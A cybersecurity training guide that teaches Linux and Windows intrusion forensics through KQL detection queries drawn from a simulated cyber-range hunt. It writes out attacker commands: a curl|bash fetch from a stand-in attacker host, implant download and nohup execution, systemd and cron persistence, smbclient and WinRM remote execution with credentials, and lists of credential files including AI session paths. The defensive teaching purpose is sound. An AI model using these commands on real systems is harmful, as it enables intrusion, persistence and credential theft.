# LINUX FORENSICS STUDY GUIDE
## Derived from Operation Silent Corridor — Octo Tempest Hunt
### Burak Ar | AI Security Consulting Practice | May 2026

---

# HOW TO USE THIS GUIDE

Every lesson in this guide comes from something you personally
found during the Silent Corridor hunt. Each concept is tied to
a real event, a real timestamp, and a real query you ran.

Study one section per day. For each concept, ask yourself:
"What query would I run to find this?" Then write it down.
That habit is how you build forensic intuition.

---

# PART 1 — FOUNDATIONS

## 1.1 The Telemetry Hierarchy

Every Linux system generates telemetry at four levels.
Understanding which level to query determines whether you find
the evidence or miss it.

```
LEVEL 4 — APPLICATION (easiest to evade)
  LinuxShellHistory_CL
  What it records: commands the user typed interactively
  What it misses: automated processes, non-interactive shells
  Silent Corridor: found all of a.kumar's reconnaissance commands
                   missed helix-update's autonomous tool calls

LEVEL 3 — SYSMON (application layer monitoring)
  LinuxProcess_CL   — process creation and execution
  LinuxNetwork_CL   — network connections
  LinuxFile_CL      — file create/modify/delete
  LinuxAuth_CL      — authentication events
  What it records: most attacker actions in interactive sessions
  What it misses: processes that don't register with Sysmon hooks
  Silent Corridor: found the full attack chain, PID tree, file drops

LEVEL 2 — AUDITD (OS security layer)
  LinuxAudit_CL
  What it records: security events — logins, sudo, file access
  What it misses: depends on audit rules configured
  Silent Corridor: found sancadmin's sudo activity at 20:49
                   found watch-rule key activations

LEVEL 1 — SYSCALL (kernel layer, hardest to evade)
  LinuxSyscall_CL
  What it records: every kernel system call
  What it misses: nothing (but expensive to query — cold tier)
  Silent Corridor: revealed helix-update's autonomous playbook
                   found AuditKey watch-rule categories
                   only table with PPID 34616 children
```

**The rule:** when you cannot find something in Sysmon tables,
go down one level. Attackers can evade Sysmon. They cannot
evade the kernel.

---

## 1.2 PID Trees — Reading Parent-Child Relationships

A PID (Process ID) is a unique number assigned to every process.
PIDs always increase. A lower PID ran before a higher PID.

**Key columns in LinuxProcess_CL:**
```
TargetProcessId          → the spawned process (child PID)
ActingProcessId          → the process that spawned it (parent PID)
TargetProcessCommandLine → what the child ran
ActingProcessCommandLine → what the parent ran
TargetProcessFilePath    → where the child binary lives
```

**Silent Corridor PID tree:**
```
32260  (-bash)           ← a.kumar's interactive login shell
  ↓
34608  (curl install.sh) ← curl fetching the C2 script
34609  (bash)            ← subshell receiving piped script
  ↓
34612  (curl helix-update) ← script downloads the implant
34615  (chmod +x)          ← script makes it executable
34616  (/tmp/helix-update) ← implant launches, PPID 1
```

**PPID 1 — the most important forensic signal:**
When a process has PPID 1, it was deliberately detached from
its parent session using nohup or a similar technique.
PPID 1 means systemd/init is the parent — the process
survives user logout.

Normal processes with PPID 1: web servers, databases, system
services — installed via package managers in /usr/bin or /opt.

Malicious processes with PPID 1: binaries in /tmp, /var/tmp,
or home directories — staged by an attacker and detached to
survive logout.

**The query template for PID trees:**
```kql
LinuxProcess_CL
| where DvcHostname == "TARGET_HOST"
| where TimeGenerated between (datetime(START) .. datetime(END))
| where ActingProcessId == "PARENT_PID"
    or TargetProcessId == "CHILD_PID"
| project TimeGenerated, ActingProcessId, ActingProcessCommandLine,
          TargetProcessId, TargetProcessCommandLine,
          TargetProcessFilePath
| sort by TimeGenerated asc
```

**Remember:** PIDs are sometimes stored as integers, sometimes
as strings. If your filter returns nothing, try both:
`Pid == 34616` AND `Pid == "34616"`

---

## 1.3 Time Windows — The Most Common Mistake

**The Silent Corridor lesson:**
Our first auth query started at 20:54. We missed sancadmin
at 20:47. A 7-minute gap hid 42 minutes of preparation.

**The rule:**
Start your time window at least 1 hour before the first
known event. End it at least 2 hours after the last known
event.

**Why attackers front-load:**
Reconnaissance and staging happen before the visible action.
The visible action (malware execution, lateral movement) is
never the first thing an attacker does. There is always a
preparation phase. Your window must capture it.

**The query template:**
```kql
LinuxAuth_CL
| where TimeGenerated between (
    datetime(INCIDENT_TIME - 1h) .. datetime(INCIDENT_TIME + 2h))
| where EventResult == "Success"
| project TimeGenerated, TargetUsername, DvcHostname,
          SrcIpAddr, LogonProtocol, AuthService
| sort by TimeGenerated asc
```

---

# PART 2 — RECONNAISSANCE TACTICS

## 2.1 Initial Reconnaissance Commands

When an attacker first lands on a Linux system, they run
a predictable set of commands to understand their environment.

**The standard recon sequence:**
```bash
hostname          # what machine am I on?
id                # what user am I?
whoami            # confirm username
uname -a          # kernel version, OS
cat /etc/os-release  # distribution info
sudo -l           # what can I run as root?
groups            # what groups am I in?
ls -la ~/.ssh/    # do I have SSH keys?
cat .env          # any credentials in env files?
docker ps         # is Docker running?
ps aux            # what processes are running?
netstat -tulpn    # what ports are listening?
ip a              # network interfaces
```

**Silent Corridor evidence:**
sancadmin ran hostname, id, whoami, sudo -u a.kumar groups,
and read .env and handoff-notes.md within 5 minutes of
landing on GF-DEV01 at 20:48 UTC.

**The detection query:**
```kql
LinuxShellHistory_CL
| where TimeGenerated between (datetime(START) .. datetime(END))
| where Computer == "TARGET"
| where Command has_any (
    "whoami","id","hostname","uname","sudo -l","groups",
    "cat .env","docker ps","ps aux","netstat","ip a",
    "ls -la ~/.ssh")
| project TimeGenerated, ShellUser, Command
| sort by TimeGenerated asc
```

---

## 2.2 Application Reconnaissance

After basic host recon, attackers target specific applications.
In developer environments they look for:
- Source code (to understand the app and find hardcoded secrets)
- Configuration files (.env, config.yaml, settings.py)
- Docker files (to understand container setup)
- Git history (to find credentials committed to history)
- AI session files (novel — contains dev conversation context)

**Silent Corridor sequence at 21:36–21:46:**
```bash
git pull                              # fetch latest code
docker ps                            # check containers
cat .env.example                     # read config template
cat src/*.js                         # read source code
cat Dockerfile                       # read container config
nano docker-compose.yml              # MODIFIED backdoor in
cat ~/.claude/projects/.../key.jsonl # AI session exfiltration
cat ~/.codex/sessions/helix-data.json # Codex session exfiltration
```

**The novel attack vector — AI session files:**
Developers discuss their code with AI assistants. Those
conversations contain API keys, database credentials, and
architecture details. Files at:
- ~/.claude/projects/[project]/
- ~/.codex/sessions/
- ~/.continue/sessions/

These are unmonitored on most systems. Add file integrity
monitoring to these paths for developer workstations.

---

# PART 3 — DELIVERY TACTICS

## 3.1 The curl|bash Pattern

The most common Linux malware delivery technique.
```bash
curl -fsSL https://attacker.com/install.sh | bash
```

**What happens at the kernel level:**
1. bash spawns curl (PID A) and a subshell (PID B) simultaneously
2. curl fetches the script and pipes its contents to the subshell
3. The subshell executes each line of the script
4. The script spawns child processes (curl again, chmod, nohup)
5. The final binary launches with PPID 1

**Flags in the command:**
```
-f  = fail silently (no output on HTTP errors)
-s  = silent mode (no progress bar)
-S  = show errors even in silent mode
-L  = follow redirects
```

**Why PPID 1 matters:**
The final binary spawned by nohup becomes a child of systemd.
If you kill the user session, the implant keeps running.
If you log out, the implant keeps running.
It will only stop if explicitly killed or if the system reboots.

**The detection query:**
```kql
LinuxProcess_CL
| where TargetProcessCommandLine has_any (
    "curl","wget","bash","sh")
| where TargetProcessCommandLine has_any (
    "install.sh","| bash","| sh","/tmp/")
| project TimeGenerated, DvcHostname, ActorUsername,
          TargetProcessCommandLine, ActingProcessCommandLine
| sort by TimeGenerated asc
```

---

## 3.2 The Three-Binary Pattern

Every Linux malware deployment uses three binaries:

```
FETCH   → curl, wget, python3 -c 'urllib...'
           Downloads the payload to disk

CONTROL → chmod +x
           Makes it executable (Linux files are not executable
           by default — attackers must explicitly grant this)

EXECUTE → nohup, bash, sh, python3
           Runs it persistently
```

**Silent Corridor:**
```
curl -fsSL .../helix-update -o /tmp/helix-update  (FETCH)
chmod +x /tmp/helix-update                         (CONTROL)
nohup /tmp/helix-update                            (EXECUTE)
```

**Why /tmp?**
- Writable by any user without elevated permissions
- Not monitored by most security tools
- Files persist until reboot (unlike /dev/shm)
- Standard Linux path — doesn't trigger path-based alerts

**Detection rule:** any process in /tmp that has been
chmod +x'd and launched via nohup = immediate incident.

---

## 3.3 SFTP File Transfer (Living Off the Land)

Attackers use SFTP to transfer files instead of curl/wget
to avoid detection tools that watch for download commands.

**How it works:**
When you SSH into a machine, the SSH daemon starts an
SFTP subsystem (/usr/lib/openssh/sftp-server) that allows
file transfer without any interactive shell commands.

The attacker connects via SSH client, uses SFTP to put files,
then disconnects. No curl, no wget, no shell history.

**Silent Corridor:**
helix-sync and hbsync.exe were written by sftp-server, not by
any interactive command. This is why they didn't appear in
shell history.

**How to detect:**
```kql
LinuxFile_CL
| where ActingProcessFilePath has "sftp-server"
| where EventType == "FileCreated"
| project TimeGenerated, DvcHostname, TargetFilePath,
          ActorUsername, ActingProcessFilePath
| sort by TimeGenerated asc
```

---

# PART 4 — PERSISTENCE TACTICS

## 4.1 systemd Service Persistence

The most durable persistence mechanism on modern Linux.
A systemd service survives: user logout, process kills,
and system reboots.

**How attackers install it:**
```bash
# Copy binary to standard location
sudo cp /tmp/helix-sync /usr/local/bin/helix-sync
sudo chmod +x /usr/local/bin/helix-sync

# Create service unit file
sudo cat > /etc/systemd/system/helix-sync.service << EOF
[Unit]
Description=Helix Sync Service

[Service]
ExecStart=/usr/local/bin/helix-sync
Restart=always

[Install]
WantedBy=multi-user.target
EOF

# Enable and start
sudo systemctl enable helix-sync
sudo systemctl start helix-sync
```

**How to detect:**
```kql
LinuxProcess_CL
| where TargetProcessCommandLine has_any (
    "systemctl enable","systemctl start",
    "/etc/systemd/system/")
| where ActorUsername != "root"  // non-root enabling services is suspicious
| project TimeGenerated, DvcHostname, ActorUsername,
          TargetProcessCommandLine
```

**Cleanup:** disable the service AND delete the unit file:
```bash
sudo systemctl stop helix-sync
sudo systemctl disable helix-sync
sudo rm /etc/systemd/system/helix-sync.service
sudo rm /usr/local/bin/helix-sync
```

---

## 4.2 SSH Authorized Keys Backdoor

Adding a public key to ~/.ssh/authorized_keys grants permanent
passwordless SSH access. The key survives password resets.

**Format of an SSH public key:**
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA... comment@host
                                          ^^^^^^^^^^^^
                                          This is the "comment"
                                          Often reveals attacker identity
```

**Silent Corridor:**
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPSeUDH4... octotempest@operator
```

The comment `octotempest@operator` is the actor's handle —
the strongest single attribution signal in the entire hunt.
Threat intel databases index SSH key comments. This string
links this attack to every other Octo Tempest operation.

**How to detect:**
```kql
LinuxFile_CL
| where TargetFilePath has "authorized_keys"
| where EventType in ("FileCreated","FileModified")
| project TimeGenerated, DvcHostname, ActorUsername,
          ActingProcessName, ActingProcessCommandLine,
          TargetFilePath
| sort by TimeGenerated asc
```

**The forensic rule:** check the comment on every new
authorized_keys entry. Legitimate IT operations use
descriptive comments like "admin@company.com" or
"ansible-deployment". Attackers use handles.

---

## 4.3 cron Persistence

```bash
# Add to crontab
echo "@reboot /tmp/malware" >> /etc/crontab
crontab -e  # edit user crontab

# Common persistence entries
@reboot /tmp/malware          # run on every boot
*/5 * * * * /tmp/malware      # run every 5 minutes
0 2 * * * /tmp/malware        # run every night at 2am
```

**Detection:**
```kql
LinuxProcess_CL
| where TargetProcessCommandLine has_any (
    "crontab","cron","@reboot","*/")
| where TargetProcessCommandLine has "/tmp/"
| project TimeGenerated, DvcHostname, ActorUsername,
          TargetProcessCommandLine
```

---

# PART 5 — LATERAL MOVEMENT TACTICS

## 5.1 SSH Lateral Movement

After compromising one host, attackers use SSH to reach others.

**Indicators:**
- SSH success from an internal IP (VPN tunnel address like 10.x.x.x)
- Same external IP appearing on multiple accounts
- Account used on a host it has never accessed before (check baseline)

**Silent Corridor:**
```
External IP 194.36.110.139 → VPN → 10.1.0.120 (tunnel IP)
10.1.0.120 → SSH to GF-DEV01 as a.kumar (3 failures then success)
```

**The detection query:**
```kql
LinuxAuth_CL
| where EventResult == "Success"
| where LogonProtocol == "SSH"
| summarize
    HostCount=dcount(DvcHostname),
    Hosts=make_set(DvcHostname),
    IPs=make_set(SrcIpAddr),
    First=min(TimeGenerated)
  by TargetUsername
| where HostCount > 1
| sort by HostCount desc
```

---

## 5.2 Ligolo-ng Tunnel Pivoting

Ligolo-ng is an open source network tunneling framework.
It creates an encrypted tunnel from a compromised host to
the attacker's machine, allowing the attacker to reach
network segments that are otherwise inaccessible.

**How it works:**
1. Attacker deploys ligolo agent on compromised host (helix-sync)
2. Agent connects back to attacker's ligolo proxy server
3. Attacker gets a virtual network interface on their machine
4. All traffic to the target network routes through the tunnel
5. Attacker can now reach hosts the compromised machine can see

**Silent Corridor:**
helix-sync was Ligolo-ng disguised as an application sync service.
Once the tunnel was established, the attacker could reach GF-WS01
(10.1.0.133) which was in a network segment inaccessible from
the attacker's external IP.

**Detection:** look for processes that establish outbound
connections to the attacker's C2 IP on non-standard ports,
especially from service accounts or daemon processes:
```kql
LinuxNetwork_CL
| where DstIpAddr !startswith "10."
| where DstIpAddr !startswith "192.168."
| where ActingProcessFilePath has_any (
    "/usr/local/bin","/opt","/tmp")
| project TimeGenerated, DvcHostname, ActingProcessFilePath,
          DstIpAddr, DstPortNumber
| sort by TimeGenerated asc
```

---

## 5.3 SMB Lateral Movement

Windows shares (SMB) allow file transfers between Windows hosts.
Admin shares (C$, ADMIN$, IPC$) require administrator credentials.

**smbclient syntax:**
```bash
# List available shares
smbclient -L //10.1.0.133 -U "domain/user%password"

# Transfer a file
smbclient //10.1.0.133/C$ -U "domain/user%password" \
  -c "put /local/file Remote/Path/file"

# Execute remote commands (via IPC$)
smbclient //10.1.0.133/IPC$ -U "domain/user%password"
```

**SAMR enumeration via IPC$:**
When an attacker connects to IPC$ and makes SAMR (Security
Account Manager Remote) protocol calls, they are enumerating:
- Domain users and groups
- Password policies
- Group memberships (who is a domain admin?)

This is reconnaissance for the next pivot target.

**Detection in WindowsAuth_CL:**
```kql
WindowsAuth_CL
| where LogonType == "3"  // Network logon
| where TargetUsername !has "$"  // Exclude machine accounts
| where EventResult == "Success"
| where SrcIpAddr !startswith "10."  // External source
| project TimeGenerated, DvcHostname, TargetUsername,
          SrcIpAddr, LogonType
| sort by TimeGenerated asc
```

---

## 5.4 WinRM Remote Execution

WinRM (Windows Remote Management) runs on port 5985 (HTTP)
and 5986 (HTTPS). PowerShell's Invoke-Command uses it for
remote code execution.

**Attacker syntax:**
```powershell
$cred = New-Object System.Management.Automation.PSCredential(
  'domain\user',
  (ConvertTo-SecureString 'password' -AsPlainText -Force))

Invoke-Command -ComputerName 10.1.0.133 -Port 5985 `
  -Credential $cred `
  -ScriptBlock { <encoded payload> }
```

**Silent Corridor payload:**
The ScriptBlock contained a base64-encoded PowerShell script
that downloaded helix-build-agent.exe from sync.abordsecurity.space
and executed it. Two layers of encoding:
1. Outer: UTF-16-LE base64 (standard -EncodedCommand)
2. Inner: UTF-8 base64 containing the download URL

**Detection:**
```kql
WindowsPowerShell_CL
| where ScriptBlockText has "Invoke-Command"
| where ScriptBlockText has_any ("FromBase64","EncodedCommand",
    "DownloadFile","WebClient")
| project TimeGenerated, Computer, ScriptBlockText
| sort by TimeGenerated asc
```

---

# PART 6 — CREDENTIAL ACCESS

## 6.1 Credentials in Files

Developers store credentials in configuration files.
Attackers read them immediately after gaining access.

**Common credential files:**
```
.env                    # application environment variables
config.yaml/.json       # application configuration
~/.aws/credentials      # AWS access keys
~/.kube/config          # Kubernetes cluster credentials
~/.npmrc                # npm authentication tokens
~/.gitconfig            # git credentials
~/.ssh/id_*             # SSH private keys
docker-compose.yml      # database passwords, API keys
```

**Silent Corridor:**
The attacker read a.kumar's .aws/credentials (confirmed
working via aws s3 ls returning rc=0), .kube/config
(via kubectl), and two AI session files containing
development conversation history with embedded secrets.

**Detection:**
```kql
LinuxSyscall_CL
| where AuditKey in (
    "aws_creds","kube_creds","ssh_user_keys",
    "claude_data","codex_data","projects")
| where isnotempty(Comm)
| summarize Count=count() by Comm, AuditKey
| sort by Count desc
```

---

## 6.2 Credentials in Plaintext Shell History

Attackers accidentally (or carelessly) include credentials
in shell commands. Shell history captures everything.

**Silent Corridor:**
```bash
smbclient //10.1.0.133/C$ -U "greenfield.local/t.harris%Summer2025!"
```

This command exposed t.harris's domain password in plaintext
in LinuxShellHistory_CL. Anyone with Sentinel access could
read it. The password needed to be rotated immediately.

**The forensic rule:** always search shell history for
credential patterns after a compromise:
```kql
LinuxShellHistory_CL
| where Command has_any ("-U","--password","-p ",
    "password=","passwd","secret","token","key=")
| where Command !has "kubectl" // reduce noise
| project TimeGenerated, ShellUser, Command
| sort by TimeGenerated asc
```

---

# PART 7 — NETWORK FORENSICS

## 7.1 Identifying C2 Beaconing

C2 beaconing is regular outbound communication from an
implant to the attacker's server. Characteristics:
- Regular interval (every 30 seconds, every 5 minutes)
- External destination IP not in normal baseline
- Same port repeatedly (usually 443 or 80)
- Often a process not normally making network connections

**Silent Corridor:**
```
helix-sync → sync.abordsecurity.space — every 30 seconds
Container (172.17.0.2) → 104.16.0.34:443 — repeated
root process → 34.245.102.249:443 — at 01:14 UTC
```

**Detection query for beaconing:**
```kql
LinuxNetwork_CL
| where DstIpAddr !startswith "10."
| where DstIpAddr !startswith "192.168."
| where DstIpAddr != "127.0.0.1"
| summarize
    Count=count(),
    First=min(TimeGenerated),
    Last=max(TimeGenerated),
    Span=datetime_diff("minute",max(TimeGenerated),min(TimeGenerated))
  by DstIpAddr, DstPortNumber, ActingProcessName, DvcHostname
| where Count > 5
| extend BeaconInterval = Span / Count
| sort by Count desc
```

A BeaconInterval of ~0.5 minutes (30 seconds) is a classic
Sliver/Cobalt Strike beacon pattern.

---

## 7.2 DNS Queries as Attack Signals

DNS is the first thing that happens in most attacks.
Before any malicious connection, the attacker's domain
must be resolved.

**Silent Corridor:**
CLOSED-5 was a DNS query alert for dl.abordsecurity.space
firing at 21:50. T1 closed it as baseline traffic.
The correct response: what process made this DNS query?

```kql
// Find the process that made the suspicious DNS query
LinuxProcess_CL
| where TimeGenerated between (
    datetime(2026-04-30T21:48:00Z) .. datetime(2026-04-30T21:56:00Z))
| where TargetProcessCommandLine has "dl.abordsecurity"
    or ActingProcessCommandLine has "dl.abordsecurity"
| project TimeGenerated, ActorUsername, TargetProcessCommandLine
```

This query at 21:50 would have found the curl command and
stopped the investigation before helix-update executed.

**The rule:** DNS query to unknown domain → find the process
→ find what it downloaded → classify the download.
Never close a DNS alert without running this follow-up.

---

## 7.3 The CDN Problem

Modern attackers host C2 infrastructure behind CDN providers
(Cloudflare, Fastly, Akamai) to prevent IP-based blocking.

**Silent Corridor:**
dl.abordsecurity.space resolved to 104.21.57.185 — a Cloudflare
IP shared by thousands of legitimate websites. Blocking this IP
would break those sites.

**The solution:**
Block the domain (dl.abordsecurity.space), not the IP.
The domain is specific to the attacker. The IP is shared.

DNS-based blocking via your DNS resolver or firewall FQDN
rules is the correct control. IP blocking is insufficient
when attackers use shared CDN infrastructure.

---

# PART 8 — ALERT TRIAGE

## 8.1 The Three Context Questions

For every alert, answer these before classifying:

```
WHO   — what account? what process? what parent process?
WHEN  — does the timing correlate with other events?
WHERE — what host? what network destination?
```

If any answer connects to something suspicious you are
already seeing — it is probably signal.

**Silent Corridor application to CLOSED-5:**
```
WHO:   curl process, running as a.kumar
WHEN:  21:50 — exactly during the attack window
WHERE: destination dl.abordsecurity.space — unknown domain
```

All three answered, all three suspicious. This was a
True Positive closed as FP without investigation.

---

## 8.2 Alert Timing as Forensic Evidence

Even false positives have forensic value when their timing
correlates with an incident.

**Silent Corridor:**
Four alerts (CLOSED-1 through CLOSED-4) fired at exactly
23:47 — the same minute t.harris RDP'd into GF-WS01.
T1 correctly identified them as first-logon noise.
But the timing proves t.harris logged into GF-WS01 at 23:47.
That timestamp is forensic evidence even if the alerts were FP.

**The rule:** don't just ask "is this alert real?"
Ask "what does the timing tell me about what was happening?"

---

## 8.3 The Credential Testing Pattern

Auth failures followed by a single success from an unusual
source = credential testing.

```
Multiple failures → attacker has credential, validating it
Single success    → confirmed valid, proceed to full access
```

**Silent Corridor:**
```
21:32:54  a.kumar SSH to GF-DEV01 FAILED
21:33:04  a.kumar SSH to GF-DEV01 FAILED
21:33:23  a.kumar SSH to GF-DEV01 FAILED
21:34:01  a.kumar SSH to GF-DEV01 SUCCESS ← confirmed valid
```

This pattern in auth logs means: the attacker had the
credential from a previous compromise and was confirming
it worked before committing to a full interactive session.

---

# PART 9 — TOOLS REFERENCE

## 9.1 Linux Binaries — Quick Reference

### FETCH (download tools)
```
curl   — transfer data from URLs, supports many protocols
wget   — download files from the web, resumes supported
python3 -c 'import urllib...' — Python-based download
scp    — secure copy over SSH
sftp   — secure file transfer (no shell history)
```

### CONTROL (permission tools)
```
chmod  — change file permissions (+x = make executable)
chown  — change file ownership
chattr — change file attributes (+i = immutable)
```

### EXECUTE (execution tools)
```
nohup  — run command immune to hangups (survives logout)
bash   — execute shell commands
sh     — execute shell script
python3 — execute Python script
screen/tmux — persistent terminal sessions
```

### RECONNAISSANCE
```
hostname  — system name
id/whoami — current user and groups
uname -a  — kernel and OS info
ps aux    — running processes
netstat -tulpn — listening ports (older systems)
ss -tlnp  — listening ports (modern systems)
ip a      — network interfaces
cat /etc/passwd — user accounts
cat /etc/shadow — password hashes (requires root)
```

### LATERAL MOVEMENT
```
ssh        — remote shell access
smbclient  — access Windows SMB shares from Linux
nc/ncat    — port scanning and connections
pwsh       — PowerShell Core on Linux
python3 [wmi_exec.py] — WMI remote execution
```

### CLOUD TOOLS
```
aws        — AWS CLI (s3 ls = enumerate buckets)
kubectl    — Kubernetes cluster management
docker     — container management
gcloud     — Google Cloud CLI
az         — Azure CLI
```

### TUNNELING
```
ligolo-ng  — network tunneling agent (Silent Corridor: helix-sync)
chisel     — HTTP tunneling
socat      — general purpose relay
ssh -L     — SSH local port forwarding
```

---

## 9.2 Windows Techniques — Quick Reference

### Authentication
```
EventID 4624  — successful logon
EventID 4625  — failed logon
EventID 4648  — logon with explicit credentials
LogonType 3   — network logon (SMB, WMI, etc.)
LogonType 10  — remote interactive (RDP)
```

### SAMR Enumeration
When: attacker connects to IPC$ via SMB
Purpose: enumerate domain users, groups, password policy
Detection: SMB logon to IPC$ from non-server host

### WinRM (Windows Remote Management)
Port 5985 (HTTP) or 5986 (HTTPS)
Used by: PowerShell Invoke-Command, Enter-PSSession
Detection: WindowsPowerShell_CL ScriptBlockText

### Living Off the Land (LOLBins)
Legitimate Windows binaries abused for malicious purposes:
```
certutil -urlcache  — download files
bitsadmin           — download files
mshta               — execute scripts
regsvr32            — execute DLLs
rundll32            — execute DLLs
wmic                — WMI queries and execution
schtasks            — create scheduled tasks
sc                  — service creation
net user/group      — account enumeration
```

---

# PART 10 — QUERY PATTERNS

## 10.1 The Standard Investigation Queries

Save these. You will use them on every investigation.

**1. Who authenticated and from where:**
```kql
LinuxAuth_CL
| where TimeGenerated between (datetime(START) .. datetime(END))
| where EventResult == "Success"
| project TimeGenerated, TargetUsername, DvcHostname,
          SrcIpAddr, LogonProtocol, AuthService
| sort by TimeGenerated asc
```

**2. What commands did a user type:**
```kql
LinuxShellHistory_CL
| where TimeGenerated between (datetime(START) .. datetime(END))
| where ShellUser == "USERNAME"
| project TimeGenerated, ShellUser, Pwd, Command, ReturnCode
| sort by TimeGenerated asc
```

**3. What processes ran on a host:**
```kql
LinuxProcess_CL
| where DvcHostname == "HOST"
| where TimeGenerated between (datetime(START) .. datetime(END))
| where ActorUsername == "USERNAME"
| project TimeGenerated, ActorUsername, ActingProcessCommandLine,
          TargetProcessCommandLine, TargetProcessFilePath
| sort by TimeGenerated asc
```

**4. What files were created:**
```kql
LinuxFile_CL
| where DvcHostname == "HOST"
| where TimeGenerated between (datetime(START) .. datetime(END))
| where EventType == "FileCreated"
| where TargetFilePath !has "node_modules"
| project TimeGenerated, TargetFilePath, ActorUsername,
          ActingProcessName, ActingProcessCommandLine
| sort by TimeGenerated asc
```

**5. What external connections were made:**
```kql
LinuxNetwork_CL
| where DvcHostname == "HOST"
| where TimeGenerated between (datetime(START) .. datetime(END))
| where DstIpAddr !startswith "10."
| where DstIpAddr !startswith "192.168."
| where DstIpAddr != "127.0.0.1"
| project TimeGenerated, SrcIpAddr, DstIpAddr, DstPortNumber,
          ActingProcessName, ActorUsername
| sort by TimeGenerated asc
```

**6. Cross-host account activity (lateral movement signal):**
```kql
LinuxAuth_CL
| where TimeGenerated between (datetime(START) .. datetime(END))
| where EventResult == "Success"
| summarize
    HostCount=dcount(DvcHostname),
    Hosts=make_set(DvcHostname),
    IPs=make_set(SrcIpAddr),
    First=min(TimeGenerated)
  by TargetUsername
| where HostCount > 1
| sort by HostCount desc
```

**7. Find what a specific PID spawned:**
```kql
LinuxProcess_CL
| where ActingProcessId == "PARENT_PID"
    or TargetProcessId == "CHILD_PID"
| project TimeGenerated, ActingProcessId, ActingProcessCommandLine,
          TargetProcessId, TargetProcessCommandLine, TargetProcessFilePath
| sort by TimeGenerated asc
```

**8. AuditKey watch-rule activations:**
```kql
LinuxSyscall_CL
| where Exe has "BINARY_NAME"
| where isnotempty(AuditKey)
| summarize Count=count() by AuditKey, Comm, Exe
| sort by Count desc
```

---

## 10.2 Debugging Empty Results

When a query returns nothing:

**Step 1 — Remove filters one by one:**
Start with the most specific filter (username, PID) and
remove them to see if data exists with looser criteria.

**Step 2 — Check field types:**
PIDs may be stored as integer or string. Try both:
`Pid == 34616` and `Pid == "34616"`

**Step 3 — Check time window:**
Extend it. Events may have been logged slightly before or
after your expected window due to ingestion delays.

**Step 4 — Check table population:**
Run `TABLE | take 5` to confirm the table has data in
your time range and to see what field names actually exist.

**Step 5 — Try a different table:**
The event may be in a different telemetry source.
Auth events → LinuxAuth_CL
Process events → LinuxProcess_CL
File events → LinuxFile_CL
Network events → LinuxNetwork_CL
Kernel events → LinuxSyscall_CL
Raw logs → Syslog, LinuxAudit_CL

---

# SUMMARY — THE 10 RULES

1. Extend time windows. Start 1 hour before, end 2 hours after.
2. PIDs always increase. Lower PID = earlier execution.
3. PPID 1 = nohup detachment. Binary in /tmp + PPID 1 = incident.
4. DNS query to unknown domain → find the process → find the download.
5. /tmp is the attacker staging area. Monitor everything there.
6. Shell history records what humans type. Process table records everything.
7. SFTP transfers leave no shell history. Check LinuxFile_CL.
8. Credentials in plaintext shell history need immediate rotation.
9. SSH key comments are attribution signals. Read them.
10. When Sysmon tables return nothing, go to Syscall/Auditd.

---

*Study guide derived from Operation Silent Corridor — May 2026*
*Burak Ar | AI Security Consulting Practice*
*Built on live Azure Sentinel | 1,800-student cyber range*
